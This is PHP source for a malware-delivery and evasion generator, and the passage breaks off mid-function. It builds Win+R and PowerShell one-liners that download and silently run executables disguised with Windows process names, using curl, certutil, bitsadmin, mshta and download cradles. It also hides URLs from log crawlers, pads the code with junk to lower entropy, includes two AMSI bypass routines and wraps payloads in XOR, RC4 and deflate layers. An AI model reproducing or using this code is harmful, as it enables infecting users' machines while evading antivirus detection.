<?php
require_once dirname(__DIR__) . '/app/config.php';



function xorHex($str, $key) {
    $out = "";
    for ($i = 0; $i < strlen($str); $i++) {
        $out .= sprintf("%02x", ord($str[$i]) ^ ord($key[$i % strlen($key)]));
    }
    return $out;
}

/**
 * Win+R morphing: direct EXE download via native Windows tools.
 * Bypasses PowerShell/AMSI entirely.  Fits in 259 chars (Run dialog limit).
 *
 * Methods rotate randomly: curl, curl+env-split, mshta+curl, BitsTransfer,
 * certutil, PowerShell DownloadFile.  Each call returns a structurally
 * different command with random filenames, paths and flag orderings.
 */
function winr_morph_direct(string $downloadUrl): string {
    $max  = winr_max_len();                    // 259
    $url  = str_replace(["'", '"', "\r", "\n", '\\', '`', '^'], '', $downloadUrl);

    // Realistic temp filename —— looks like legit Windows svchost / updater
    $stems = [
        'RuntimeBroker','SearchHost','msedge_up','OneDriveUp',
        'SecurityHealth','WinStore','MusNotify','dllhost',
        'ctfmon','ShellExp','SystemSettings','WmiPrvSE',
        'spoolsv','taskhostw','sihost','consent',
    ];
    $stem = $stems[array_rand($stems)] . random_int(10, 99);

    $tp   = random_int(0, 1) ? '%temp%' : '%tmp%';
    $fp   = $tp . '\\' . $stem . '.exe';           // full path
    $envP = '$env:' . (random_int(0, 1) ? 'temp' : 'tmp') . '\\' . $stem . '.exe';

    // ── method generators ────────────────────────────────────────
    $pool = [];

    // 1. curl direct  (Win10 1803+ built-in — lowest detection)
    $pool[] = "cmd /c curl -sLo {$fp} {$url}&&start /b {$fp}";

    // 2. curl -sSk variant + renamed flag order
    $curlF = random_int(0, 1) ? '-sSLko' : '-skLo';
    $pool[] = "cmd /c curl {$curlF} {$fp} {$url}&&start /b {$fp}";

    // 3. curl via delayed expansion  (hides "curl" keyword in static scan)
    $sp = random_int(1, 3);
    $a  = substr('curl', 0, $sp);
    $b  = substr('curl', $sp);
    $pool[] = "cmd /v /c \"set a={$a}&set b={$b}&!a!!b! -sLo {$fp} {$url}&start {$fp}\"";

    // 4. mshta hidden window + curl  (Win+R → hidden cmd)
    $pool[] = 'mshta vbscript:Execute("CreateObject(""WScript.Shell"").Run ""cmd /c curl -sLo '
              . $fp . ' ' . $url . '&&' . $fp . '"",0:close")';

    // 5. PowerShell Start-BitsTransfer  (no irm/iex/DownloadString pattern)
    $pool[] = "powershell -w h Start-BitsTransfer '{$url}' {$envP};& {$envP}";

    // 6. PowerShell DownloadFile  (minimal, no iex, no irm)
    $pool[] = "powershell -w h \"(New-Object Net.WebClient).DownloadFile('{$url}','{$envP}');saps {$envP}\"";

    // 7. certutil  (LOLBAS classic)
    $pool[] = "cmd /c certutil -urlcache -f {$url} {$fp}&&start /b {$fp}";

    // 8. bitsadmin  (legacy fallback)
    $pool[] = "cmd /c bitsadmin /transfer j /download /priority high {$url} {$fp}&{$fp}";

    // Shuffle, return first that fits 259
    shuffle($pool);
    foreach ($pool as $cmd) {
        if (strlen($cmd) <= $max) {
            return $cmd;
        }
    }
    // ultra-short fallback
    return "cmd /c curl -sLo %temp%\\s.exe {$url}&&%temp%\\s.exe";
}

/** Win+X: short command without heavy obfuscation. */
function winx_short_command(string $url, string $ua = ''): string {
    $url = str_replace(["'", '"', "\r", "\n"], '', $url);
    $urlLit = "'" . str_replace("'", "''", $url) . "'";
    if ($ua === '') {
        return match (random_int(0, 1)) {
            1 => '(irm ' . $urlLit . ')|iex',
            default => 'iex(irm ' . $urlLit . ')',
        };
    }
    $uaLit = "'" . str_replace("'", "''", $ua) . "'";
    $tag = str_starts_with($ua, 'WUA/') ? substr($ua, 4) : $ua;
    $tagLit = "'" . str_replace("'", "''", $tag) . "'";
    $irm = 'irm ' . $urlLit . ' -UserAgent ' . $uaLit . " -Headers @{'X-WUA'=" . $tagLit . '}';
    return match (random_int(0, 1)) {
        1 => '(' . $irm . ')|iex',
        default => 'iex(' . $irm . ')',
    };
}

/**
 * Обфускация URL: scheme/host отдельно (host — склейка или char[]).
 * Краулер по логу не видит домен одной строкой.
 */
function ps_obfuscate_url(string $url): string {
    $url = str_replace(["'", '"', "\r", "\n"], '', $url);
    if (!preg_match('~^(https?://)([^/?#]+)(.*)$~', $url, $m)) {
        return ps_str_expr($url);
    }
    $scheme = $m[1];
    $host = $m[2];
    $path = $m[3];

    $hostExpr = match (random_int(0, 2)) {
        1 => ps_char_expr($host),
        2 => winr_ps_concat($host, random_int(2, min(4, max(2, strlen($host))))),
        default => '(' . winr_ps_join($host, random_int(2, min(3, max(2, strlen($host))))) . ')',
    };
    $schemeExpr = match (random_int(0, 1)) {
        1 => ps_str_expr($scheme),
        default => "'" . str_replace("'", "''", $scheme) . "'",
    };
    if ($path === '') {
        return '(' . $schemeExpr . '+' . $hostExpr . ')';
    }
    $pathExpr = match (random_int(0, 2)) {
        1 => ps_str_expr($path),
        2 => winr_ps_concat($path, random_int(2, min(4, max(2, strlen($path))))),
        default => "'" . str_replace("'", "''", $path) . "'",
    };
    return '(' . $schemeExpr . '+' . $hostExpr . '+' . $pathExpr . ')';
}

/** @deprecated используй winx_short_command */
function ps_presentable_wrap(string $ticket, string $body): string {
    unset($ticket);
    return str_replace(["\r", "\n"], '', $body);
}

function ps_rand_ident(int $min = 4, int $max = 8, bool $reset = false): string {
    static $taken = [];
    if ($reset) {
        $taken = [];
        return 'x';
    }
    $first = 'abcdefghijkmnpqrstuvwxyz';
    $rest = $first . '23456789';
    $ban = ['if', 'in', 'do', 'for', 'try', 'host', 'env', 'pid', 'pwd', 'null', 'true', 'home', 'args', 'this', 'else', 'each', 'from', 'type', 'byte', 'char', 'int'];
    do {
        $n = random_int($min, $max);
        $s = $first[random_int(0, strlen($first) - 1)];
        for ($i = 1; $i < $n; $i++) {
            $s .= $rest[random_int(0, strlen($rest) - 1)];
        }
    } while (isset($taken[$s]) || in_array($s, $ban, true));
    $taken[$s] = true;
    return $s;
}

function ps_char_expr(string $s): string {
    $codes = [];
    $n = strlen($s);
    for ($i = 0; $i < $n; $i++) {
        $codes[] = (string)ord($s[$i]);
    }
    return match (random_int(0, 2)) {
        1 => '(-join[char[]]@(' . implode(',', $codes) . '))',
        2 => '([string]::Join(\'\',[char[]](' . implode(',', $codes) . ')))',
        default => '(-join[char[]](' . implode(',', $codes) . '))',
    };
}

function ps_quote_lit(string $s): string {
    return "'" . str_replace("'", "''", $s) . "'";
}

/** Нарезает строку на короткие куски переменной длины — без длинных литералов. */
function ps_chunk_str(string $s, int $minLen = 2, int $maxLen = 7): array {
    $n = strlen($s);
    if ($n === 0) {
        return [''];
    }
    if ($minLen > $maxLen) {
        $t = $minLen;
        $minLen = $maxLen;
        $maxLen = $t;
    }
    $minLen = max(1, $minLen);
    $maxLen = max($minLen, $maxLen);
    if ($n <= $maxLen) {
        return [$s];
    }
    $out = [];
    $i = 0;
    while ($i < $n) {
        $left = $n - $i;
        if ($left <= $maxLen) {
            $out[] = substr($s, $i);
            break;
        }
        $take = random_int($minLen, $maxLen);
        if ($left - $take < $minLen) {
            $take = $left - $minLen;
        }
        $take = max($minLen, min($take, $left));
        $out[] = substr($s, $i, $take);
        $i += $take;
    }
    return $out;
}

/** Склеивает уже нарезанные куски одним из способов. */
function ps_blob_assemble(array $chunks): string {
    $lits = [];
    foreach ($chunks as $c) {
        if ($c === '') {
            continue;
        }
        if (strlen($c) <= 4 && random_int(0, 4) === 0) {
            $lits[] = ps_char_expr($c);
        } else {
            $lits[] = ps_quote_lit($c);
        }
    }
    $n = count($lits);
    if ($n === 0) {
        return "''";
    }
    if ($n === 1) {
        return $lits[0];
    }
    $mode = random_int(0, 3);
    if ($mode === 0) {
        $bits = [];
        foreach ($lits as $i => $lit) {
            $bits[] = $lit;
            if ($i < $n - 1 && random_int(0, 4) === 0) {
                $bits[] = "''";
            }
        }
        return '(' . implode('+', $bits) . ')';
    }
    if ($mode === 1) {
        return '(-join@(' . implode(',', $lits) . '))';
    }
    if ($mode === 2) {
        return '[string]::Concat(' . implode(',', $lits) . ')';
    }
    $fmt = implode('', array_map(static fn($i) => '{' . $i . '}', range(0, $n - 1)));
    return "('" . $fmt . "'-f" . implode(',', $lits) . ')';
}

/**
 * Собирает длинный blob из коротких кусков.
 * Всегда выражение: $x = <expr>
 */
function ps_blob_expr(string $s): string {
    $chunks = ps_chunk_str($s, 2, random_int(3, 4));
    return ps_blob_assemble($chunks);
}

/**
 * Размазывает blob по нескольким переменным, потом склеивает в $dstVar.
 * Возвращает statements, не expression.
 */
function ps_blob_stmts(string $dstVar, string $s): string {
    $chunks = ps_chunk_str($s, 2, random_int(3, 4));
    $groupSize = random_int(3, 5);
    $groups = array_chunk($chunks, $groupSize);
    $vars = [];
    $out = '';
    foreach ($groups as $g) {
        $v = '$' . ps_rand_ident(3, 5);
        $vars[] = $v;
        $out .= $v . '=' . ps_blob_assemble($g) . ';';
        $out .= ps_noise();
    }
    $out .= $dstVar . '=' . implode('+', $vars) . ';';
    return $out;
}

function ps_str_expr(string $s): string {
    $len = strlen($s);
    if ($len > 12) {
        return ps_blob_expr($s);
    }
    $roll = random_int(0, 4);
    if ($roll <= 1) {
        return ps_char_expr($s);
    }
    if ($roll >= 2 && $len >= 4) {
        $parts = ps_chunk_str($s, 2, max(3, (int)ceil($len / random_int(2, 3))));
        return ps_blob_assemble($parts);
    }
    return ps_quote_lit($s);
}

function ps_noise(): string {
    return match (random_int(0, 8)) {
        1 => 'try{}catch{};',
        2 => '$null=$null;',
        3 => '<#' . ps_rand_ident(5, 9) . '#>;',
        4 => 'if(0){' . '$' . ps_rand_ident(3, 5) . '=1};',
        5 => '[void]0;',
        6 => '$null=[string]::Empty;',
        default => '',
    };
}

function ps_join_noise(array $parts): string {
    $out = '';
    $n = count($parts);
    for ($i = 0; $i < $n; $i++) {
        if ($parts[$i] === '') {
            continue;
        }
        $out .= $parts[$i];
        if ($i < $n - 1) {
            $out .= ps_noise();
        }
    }
    return $out;
}

/** Cmdlet quote interruption — insert '' at random position(s) within a cmdlet name. */
function ps_quote_cmdlet(string $cmd): string {
    $len = strlen($cmd);
    if ($len <= 2) return $cmd;
    $nInserts = random_int(1, min(2, $len - 1));
    $positions = [];
    $attempts = 0;
    while (count($positions) < $nInserts && $attempts < 20) {
        $pos = random_int(1, $len - 1);
        if (!isset($positions[$pos])) {
            $positions[$pos] = true;
        }
        $attempts++;
    }
    krsort($positions);
    $result = $cmd;
    foreach (array_keys($positions) as $pos) {
        $q = random_int(0, 2) === 0 ? '""' : "''";
        $result = substr($result, 0, $pos) . $q . substr($result, $pos);
    }
    return $result;
}

/** Block comment with legitimate-looking text — lowers Shannon entropy. */
function ps_comment_pad(): string {
    $phrases = [
        'Initialize runtime configuration',
        'Process service provider context',
        'Handle system resource allocation',
        'Module dependency resolution step',
        'Network protocol handler setup',
        'Security context initialization',
        'Cache management controller init',
        'Session state verification check',
        'Component lifecycle manager load',
        'Registry configuration preloader',
        'Pipeline execution handler bind',
        'Endpoint connection adapter sync',
        'Framework assembly loader routine',
        'Diagnostic telemetry aggregation',
        'Background task scheduler update',
        'Thread synchronization primitive',
        'Virtual memory page allocation ok',
        'Kernel object handle enumeration',
        'File system watcher notification',
        'Event log subscription listener',
    ];
    return '<# ' . $phrases[random_int(0, count($phrases) - 1)] . ' #>';
}

/** Legitimate no-op junk — looks like real code, lowers entropy. Replaces suspicious ps_noise for new modes. */
function ps_legit_junk(): string {
    return match (random_int(0, 9)) {
        1 => '$null=Get-Date -UFormat %s;',
        2 => '[void][Math]::Floor(0);',
        3 => '$null=$PSVersionTable.PSVersion;',
        4 => '[GC]::Collect(0);',
        5 => '$null=$Host.Version;',
        6 => ps_comment_pad() . ';',
        7 => '$null=[Environment]::TickCount;',
        default => '',
    };
}

/** Join parts with legitimate junk and comment pads. */
function ps_join_legit(array $parts): string {
    $parts = array_values(array_filter($parts, fn($p) => $p !== '' && $p !== null));
    $out = '';
    $n = count($parts);
    for ($i = 0; $i < $n; $i++) {
        $out .= $parts[$i];
        if ($i < $n - 1 && random_int(0, 2) > 0) {
            $out .= ps_legit_junk();
        }
    }
    return $out;
}

/** .GetString / ::FromBase64String. Не .('a'+'b') — в PS 5.1 это ломает разбор. */
function ps_utf8_from_b64(string $b64Expr, bool $split = false): string {
    $enc = random_int(0, 2) === 0
        ? '[Text.Encoding]::UTF8'
        : (random_int(0, 1) ? '[Text.Encoding]::GetEncoding(65001)' : '([Text.Encoding]::UTF8)');
    $cvt = random_int(0, 1) ? '[Convert]' : '[convert]';
    $get = $split ? "('GetString')" : 'GetString';
    $from = $split ? "('FromBase64String')" : 'FromBase64String';
    return $enc . '.' . $get . '(' . $cvt . '::' . $from . '(' . $b64Expr . '))';
}

function ps_bytes_from_b64(string $b64Expr, bool $split = false): string {
    $cvt = random_int(0, 1) ? '[Convert]' : '[convert]';
    $from = $split ? "('FromBase64String')" : 'FromBase64String';
    return $cvt . '::' . $from . '(' . $b64Expr . ')';
}

function ps_iex_of(string $expr): string {
    $e = '(' . $expr . ')';
    return match (random_int(0, 2)) {
        0 => 'iex' . $e,
        1 => $e . '|iex',
        default => 'iex ' . $e,
    };
}

function ps_xor_byte(string $hexVar, string $keyVar, string $idx, string $mod): string {
    $pair = match (random_int(0, 2)) {
        0 => "[byte]('0x'+" . $hexVar . '.Substring(' . $idx . ',2))',
        1 => "[int]('0x'+" . $hexVar . '.Substring(' . $idx . ',2))',
        default => '[Convert]::ToByte(' . $hexVar . '.Substring(' . $idx . ',2),16)',
    };
    $keyCh = '[int][char]' . $keyVar . '[(' . $idx . '/2)%' . $mod . ']';
    return '[char](' . $pair . '-bxor' . $keyCh . ')';
}

function ps_xor_loop(string $dst, string $hexVar, string $keyVar, string $idx, int $keyLen): string {
    $mod = random_int(0, 1) === 1 ? (string)$keyLen : $keyVar . '.Length';
    $ch = ps_xor_byte($hexVar, $keyVar, $idx, $mod);
    $mode = random_int(0, 3);
    if ($mode === 1) {
        return "{$dst}='';{$idx}=0;while({$idx} -lt {$hexVar}.Length){{$dst}+={$ch};{$idx}+=2};";
    }
    if ($mode === 2) {
        $a = '$' . ps_rand_ident(3, 5);
        return "{$a}=@();for({$idx}=0;{$idx} -lt {$hexVar}.Length;{$idx}+=2){{$a}+={$ch}};{$dst}=(-join {$a});";
    }
    if ($mode === 3) {
        $sb = '$' . ps_rand_ident(3, 5);
        return "{$sb}=New-Object Text.StringBuilder;for({$idx}=0;{$idx} -lt {$hexVar}.Length;{$idx}+=2){[void]{$sb}.Append({$ch})};{$dst}={$sb}.ToString();";
    }
    return "{$dst}='';for({$idx}=0;{$idx} -lt {$hexVar}.Length;{$idx}+=2){{$dst}+={$ch}};";
}

function ps_xor_fn_def(string $fn): string {
    $used = [];
    $pick = static function () use (&$used): string {
        do {
            $n = '$' . ps_rand_ident(2, 3);
        } while (in_array($n, $used, true));
        $used[] = $n;
        return $n;
    };
    $h = $pick();
    $k = $pick();
    $i = $pick();
    $o = $pick();
    $mod = $k . '.Length';
    $ch = ps_xor_byte($h, $k, $i, $mod);
    $loop = match (random_int(0, 1)) {
        1 => "{$o}='';{$i}=0;while({$i} -lt {$h}.Length){{$o}+={$ch};{$i}+=2};{$o}",
        default => "{$o}='';for({$i}=0;{$i} -lt {$h}.Length;{$i}+=2){{$o}+={$ch}};{$o}",
    };
    return 'function ' . $fn . '(' . $h . ',' . $k . '){' . $loop . '};';
}

function ps_xor_call(string $dst, string $fn, string $hexVar, string $keyVar, string $idx, int $keyLen): string {
    if ($fn === '') {
        return ps_xor_loop($dst, $hexVar, $keyVar, $idx, $keyLen);
    }
    return $dst . '=' . $fn . ' ' . $hexVar . ' ' . $keyVar . ';';
}

function ps_webclient_new(string $var): string {
    $tn = match (random_int(0, 3)) {
        1 => "'Net.WebClient'",
        2 => "('Net.'+'WebClient')",
        3 => "('Net.Web'+'Client')",
        default => "'System.Net.WebClient'",
    };
    return match (random_int(0, 3)) {
        1 => "{$var}=New-Object Net.WebClient;",
        2 => "{$var}=New-Object System.Net.WebClient;",
        3 => "{$var}=[Activator]::CreateInstance([type]{$tn});",
        default => "New-Variable -Name '" . substr($var, 1) . "' -Value (New-Object Net.WebClient) -Force;",
    };
}

function ps_proxy_stmt(string $w): string {
    return "try{if({$w}.Proxy){{$w}.Proxy.Credentials=[Net.CredentialCache]::DefaultCredentials}}catch{};";
}

function ps_ua_stmt(string $w, string $ua): string {
    $hdr = random_int(0, 1) ? ps_str_expr('User-Agent') : "'User-Agent'";
    $val = ps_str_expr($ua);
    return match (random_int(0, 2)) {
        1 => "{$w}.Headers[{$hdr}]={$val};",
        2 => "{$w}.Headers['User-Agent']={$val};",
        default => "{$w}.Headers.Add({$hdr},{$val});",
    };
}

function ps_download_stmt(string $dst, string $w, string $urlExpr): string {
    $mode = random_int(0, 3);
    if ($mode === 0) {
        return "{$dst}={$w}." . winr_ds_name() . "({$urlExpr});";
    }
    $m = '$' . ps_rand_ident(3, 6);
    if ($mode === 1) {
        return "{$m}=" . ps_str_expr('DownloadString') . ";{$dst}={$w}.$m({$urlExpr});";
    }
    if ($mode === 2) {
        return "{$m}=('Down'+'loadString');{$dst}={$w}.{$m}({$urlExpr});";
    }
    return "{$m}=('Do'+'wnloadStr'+'ing');{$dst}={$w}.{$m}({$urlExpr});";
}

function ps_stage_url(string $vUrl, string $vId, string $kExpr): string {
    $idTok = random_int(0, 1) ? ps_str_expr('?id=') : "'?id='";
    $kTok = random_int(0, 1) ? ps_str_expr('&k=') : "'&k='";
    return match (random_int(0, 2)) {
        1 => "({$vUrl}+{$idTok}+{$vId}+{$kTok}+{$kExpr})",
        2 => "(-join@({$vUrl},{$idTok},{$vId},{$kTok},{$kExpr}))",
        default => "({$vUrl}+{$idTok}+{$vId}+{$kTok}+{$kExpr})",
    };
}

function ps_chain_wrap(string $body): string {
    $fn = ps_rand_ident(6, 10);
    return match (random_int(0, 4)) {
        1 => '&{' . $body . '}',
        2 => '.({' . $body . '})',
        3 => 'function ' . $fn . '{' . $body . '};' . $fn,
        4 => '&{' . $body . '}',
        default => $body,
    };
}

function ps_pref(): string {
    $bits = [];
    $bits[] = 'try{[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12}catch{};';
    if (random_int(0, 4) > 0) {
        $bits[] = "\$ErrorActionPreference='SilentlyContinue';";
    }
    if (random_int(0, 2) > 0) {
        $bits[] = "\$ProgressPreference='SilentlyContinue';";
    }
    shuffle($bits);
    return implode('', $bits);
}

/** RC4 stream cipher (symmetric — same function encrypts and decrypts). */
function rc4_crypt(string $data, string $key): string {
    $s = range(0, 255);
    $j = 0;
    $kl = strlen($key);
    for ($i = 0; $i < 256; $i++) {
        $j = ($j + $s[$i] + ord($key[$i % $kl])) % 256;
        [$s[$i], $s[$j]] = [$s[$j], $s[$i]];
    }
    $out = '';
    $i = $j = 0;
    for ($n = 0, $dl = strlen($data); $n < $dl; $n++) {
        $i = ($i + 1) % 256;
        $j = ($j + $s[$i]) % 256;
        [$s[$i], $s[$j]] = [$s[$j], $s[$i]];
        $out .= chr(ord($data[$n]) ^ $s[($s[$i] + $s[$j]) % 256]);
    }
    return $out;
}

/**
 * Polymorphic AMSI bypass — two approaches, both avoid Add-Type/DllImport:
 *   0: Dynamic memory patch via Reflection.Emit + UnsafeNativeMethods (no DllImport)
 *   1: Field patch with XOR'd char-code strings (no plaintext type names)
 *   2: No bypass — rely on clean encoding alone
 */
function ps_amsi_bypass(): string {
    // Both dynamic_patch and charcode_patch get detected by AV.
    // Bypass is disabled — rely on clean encoding to avoid signatures.
    return '';
}

/** Memory patch via Reflection.Emit delegate + UnsafeNativeMethods (no Add-Type/DllImport). */
function ps_amsi_dynamic_patch(): string {
    $used = [];
    $v = function (int $min = 3, int $max = 5) use (&$used): string {
        do { $n = ps_rand_ident($min, $max); } while (isset($used[$n]));
        $used[$n] = true;
        return '$' . $n;
    };

    $vt = $v(); $vgm = $v(); $vgp = $v();
    $vh = $v(); $vhr = $v(); $va = $v();
    $vhk = $v(); $vhrk = $v(); $vvp = $v();
    $vab = $v(); $vmb = $v(); $vtb = $v();
    $vdt = $v(); $vd = $v(); $vo = $v(); $vpb = $v();

    $sUNM = match (random_int(0, 2)) {
        0 => "('Micro'+'soft.Wi'+'n32.Uns'+'afeNati'+'veMeth'+'ods')",
        1 => "('Microsoft'+'.Win32'+'.UnsafeN'+'ative'+'Methods')",
        default => "('Mic'+'rosoft.W'+'in32.Un'+'safeNat'+'iveMet'+'hods')",
    };
    $sDll = random_int(0, 1) ? "('am'+'si'+'.dll')" : "('ams'+'i.d'+'ll')";
    $sFunc = random_int(0, 1) ? "('Am'+'siSc'+'anBu'+'ffer')" : "('Amsi'+'Scan'+'Buffer')";
    $sK32 = random_int(0, 1) ? "('ke'+'rnel'+'32')" : "('kern'+'el3'+'2')";
    $sVP = random_int(0, 1) ? "('Virt'+'ualPr'+'otect')" : "('Virtual'+'Protect')";
    $sGMH = random_int(0, 1) ? "('Get'+'Module'+'Handle')" : "('GetM'+'odule'+'Handle')";
    $sGPA = random_int(0, 1) ? "('Get'+'Proc'+'Address')" : "('GetP'+'roc'+'Address')";
    $patch = random_int(0, 1) ? '[byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3)' : '[byte[]]@(184,87,0,7,128,195)';

    return "try{"
        . $vt . "=[AppDomain]::CurrentDomain.GetAssemblies()|%{try{\$_.GetType(" . $sUNM . ")}catch{}}|?{\$_}|Select -First 1;"
        . $vgm . "=" . $vt . ".GetMethod(" . $sGMH . ");"
        . $vgp . "=" . $vt . ".GetMethod(" . $sGPA . ",[Type[]]@([Runtime.InteropServices.HandleRef],[string]));"
        . $vh . "=" . $vgm . ".Invoke(\$null,@(" . $sDll . "));"
        . $vhr . "=[Runtime.InteropServices.HandleRef]::new(\$null," . $vh . ");"
        . $va . "=" . $vgp . ".Invoke(\$null,@(" . $vhr . "," . $sFunc . "));"
        . $vhk . "=" . $vgm . ".Invoke(\$null,@(" . $sK32 . "));"
        . $vhrk . "=[Runtime.InteropServices.HandleRef]::new(\$null," . $vhk . ");"
        . $vvp . "=" . $vgp . ".Invoke(\$null,@(" . $vhrk . "," . $sVP . "));"
        . $vab . "=[AppDomain]::CurrentDomain.DefineDynamicAssembly([Reflection.AssemblyName]::new('A'),'Run');"
        . $vmb . "=" . $vab . ".DefineDynamicModule('M');"
        . $vtb . "=" . $vmb . ".DefineType('D','Public,Sealed',[MulticastDelegate]);"
        . $vtb . ".DefineConstructor('RTSpecialName,HideBySig,Public','Standard',@([IntPtr],[Object])).SetImplementationFlags('Runtime');"
        . $vtb . ".DefineMethod('Invoke','Public,HideBySig,NewSlot,Virtual',[bool],@([IntPtr],[UIntPtr],[uint32],[uint32].MakeByRefType())).SetImplementationFlags('Runtime');"
        . $vdt . "=" . $vtb . ".CreateType();"
        . $vd . "=[Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer(" . $vvp . "," . $vdt . ");"
        . $vo . "=[uint32]0;"
        . "[void]" . $vd . ".Invoke(" . $va . ",[uint32]6,0x40,[ref]" . $vo . ");"
        . $vpb . "=" . $patch . ";"
        . "[Runtime.InteropServices.Marshal]::Copy(" . $vpb . ",0," . $va . ",6)"
        . "}catch{};";
}

/** Field patch with XOR'd char-code type/field names — no plaintext strings. */
function ps_amsi_charcode_patch(): string {
    $used = [];
    $v = function (int $min = 3, int $max = 5) use (&$used): string {
        do { $n = ps_rand_ident($min, $max); } while (isset($used[$n]));
        $used[$n] = true;
        return '$' . $n;
    };

    $vn = $v(); $vt = $v(); $vfn = $v(); $vf = $v(); $vx = $v();

    $xorKey = random_int(2, 200);

    $typeName = 'System.Management.Automation.AmsiUtils';
    $xored = [];
    for ($i = 0; $i < strlen($typeName); $i++) {
        $xored[] = (string)(ord($typeName[$i]) ^ $xorKey);
    }
    $typeCharExpr = '-join(@(' . implode(',', $xored) . ')|%{[char]($_ -bxor ' . $xorKey . ')})';

    $fieldName = 'amsiInitFailed';
    $fxored = [];
    for ($i = 0; $i < strlen($fieldName); $i++) {
        $fxored[] = (string)(ord($fieldName[$i]) ^ $xorKey);
    }
    $fieldCharExpr = '-join(@(' . implode(',', $fxored) . ')|%{[char]($_ -bxor ' . $xorKey . ')})';

    $asm = match (random_int(0, 2)) {
        0 => '[psobject].Assembly',
        1 => '([Ref]).Assembly',
        default => "[type]('ps'+'object').Assembly",
    };

    $bind = match (random_int(0, 1)) {
        0 => "([Reflection.BindingFlags](32-bor8))",
        default => "([Reflection.BindingFlags]40)",
    };

    return "try{"
        . $vn . "=" . $typeCharExpr . ";"
        . $vt . "=" . $asm . ".GetType(" . $vn . ");"
        . $vfn . "=" . $fieldCharExpr . ";"
        . $vf . "=" . $vt . ".GetField(" . $vfn . "," . $bind . ");"
        . $vf . ".SetValue(\$null,\$true)"
        . "}catch{};";
}

/** Polymorphic execution — avoids literal [scriptblock]::Create and iex signatures. */
function ps_reflect_exec(string $codeVar): string {
    $mode = random_int(0, 3);

    if ($mode === 0) {
        $tn = match (random_int(0, 2)) {
            0 => "('Scr'+'iptBl'+'ock')",
            1 => "('Script'+'Block')",
            default => "('S'+'criptB'+'lock')",
        };
        return ". ([type]{$tn})::Create({$codeVar})";
    }

    if ($mode === 1) {
        $ns = match (random_int(0, 1)) {
            0 => "('System.Management.Auto'+'mation.Scri'+'ptBlock')",
            default => "('System.Manage'+'ment.Autom'+'ation.Script'+'Block')",
        };
        $vt = '$' . ps_rand_ident(3, 5);
        $vm = '$' . ps_rand_ident(3, 5);
        return "{$vt}=[type]{$ns};{$vm}={$vt}.GetMethod('Create',[type[]]@([string]));& {$vm}.Invoke(\$null,@({$codeVar}))";
    }

    if ($mode === 2) {
        return "\$ExecutionContext.InvokeCommand.InvokeScript({$codeVar})";
    }

    // mode 3: variable method name on type
    $tn = match (random_int(0, 1)) {
        0 => "('Scr'+'iptBlock')",
        default => "('Script'+'Bl'+'ock')",
    };
    $vm = '$' . ps_rand_ident(3, 5);
    return "{$vm}='Cre'+'ate';. ([type]{$tn})::\$({$vm})({$codeVar})";
}

/** Base64 decode: [Convert]::FromBase64String is not a trigger by itself — the trigger is decode+exec combo. */
function ps_b64_decode_expr(string $b64Var): string {
    return "[Convert]::FromBase64String({$b64Var})";
}

/**
 * Второй слой: polymorphic — 6 encoding modes + reflection exec + comment pads.
 * AMSI bypass NOT included — it gets detected by AMSI before it can execute inside iex().
 */
function ps_obfuscate_script(string $script): string {
    ps_rand_ident(4, 8, true);
    $pref = ps_pref();
    $pad = ps_comment_pad();
    $amsi = ps_amsi_bypass();
    $mode = random_int(0, 5);

    if ($mode === 0) {
        // XOR hex + reflection exec + comment pads
        $key = substr(bin2hex(random_bytes(5)), 0, random_int(6, 10));
        $hex = xorHex($script, $key);
        $vk = '$' . ps_rand_ident();
        $vh = '$' . ps_rand_ident();
        $vo = '$' . ps_rand_ident();
        $vi = '$' . ps_rand_ident(3, 4);
        $body = ps_blob_stmts($vk, $key) . $pad . ps_blob_stmts($vh, $hex);
        $body .= ps_xor_loop($vo, $vh, $vk, $vi, strlen($key));
        return $pad . $amsi . $pref . ps_legit_junk() . $body . ps_reflect_exec($vo);
    }

    if ($mode === 1) {
        // Deflate + hex + reflection exec
        $deflated = gzdeflate($script, 6);
        $hexBytes = bin2hex($deflated);
        $vhx = '$' . ps_rand_ident();
        $vb = '$' . ps_rand_ident();
        $vm = '$' . ps_rand_ident();
        $vd = '$' . ps_rand_ident();
        $vr = '$' . ps_rand_ident();
        $vi = '$' . ps_rand_ident(3, 4);
        $addCmd = random_int(0, 1) ? 'Add-Type' : ps_quote_cmdlet('Add-Type');
        $add = $addCmd . ' -A System.IO.Compression;';
        $hexDecode = ps_blob_stmts($vhx, $hexBytes) . $pad
            . "{$vb}=[byte[]]::new({$vhx}.Length/2);"
            . "for({$vi}=0;{$vi} -lt {$vhx}.Length;{$vi}+=2){"
            . "{$vb}[{$vi}/2]=[byte]('0x'+{$vhx}.Substring({$vi},2))};";
        $ms = "{$vm}=[IO.MemoryStream]::new({$vb});";
        $ds = "{$vd}=[IO.Compression.DeflateStream]::new({$vm},[IO.Compression.CompressionMode]::Decompress);";
        $rd = "{$vr}=[IO.StreamReader]::new({$vd}).ReadToEnd();";
        return $pad . $amsi . $pref . $add . $hexDecode . $ms . $ds . $rd . ps_reflect_exec($vr);
    }

    if ($mode === 2) {
        // Byte-shift + base64 + comment pads
        $shift = random_int(1, 200);
        $raw = '';
        $len = strlen($script);
        for ($i = 0; $i < $len; $i++) {
            $raw .= chr((ord($script[$i]) + $shift) % 256);
        }
        $b64 = base64_encode($raw);

        $vd = '$' . ps_rand_ident();
        $vs = '$' . ps_rand_ident();
        $vi = '$' . ps_rand_ident(3, 4);
        $vb = '$' . ps_rand_ident(3, 5);

        $enc = random_int(0, 1) ? '[Text.Encoding]::UTF8' : '[System.Text.Encoding]::UTF8';

        $body = ps_blob_stmts($vb, $b64) . $pad
            . $vd . '=[Convert]::FromBase64String(' . $vb . ');'
            . "for({$vi}=0;{$vi}-lt {$vd}.Length;{$vi}++){{$vd}[{$vi}]=({$vd}[{$vi}]-{$shift}+256)%256};"
            . $vs . '=' . $enc . '.GetString(' . $vd . ');';

        return $pad . $amsi . $pref . ps_legit_junk() . $body . ps_reflect_exec($vs);
    }

    if ($mode === 3) {
        // RC4 + reflection exec + comment pads
        $key = bin2hex(random_bytes(random_int(8, 16)));
        $encrypted = rc4_crypt($script, $key);
        $b64 = base64_encode($encrypted);

        $vd = '$' . ps_rand_ident();
        $vk = '$' . ps_rand_ident();
        $vs = '$' . ps_rand_ident();
        $vi = '$' . ps_rand_ident(3, 4);
        $vj = '$' . ps_rand_ident(3, 4);
        $vn = '$' . ps_rand_ident(3, 4);
        $vt = '$' . ps_rand_ident(3, 4);
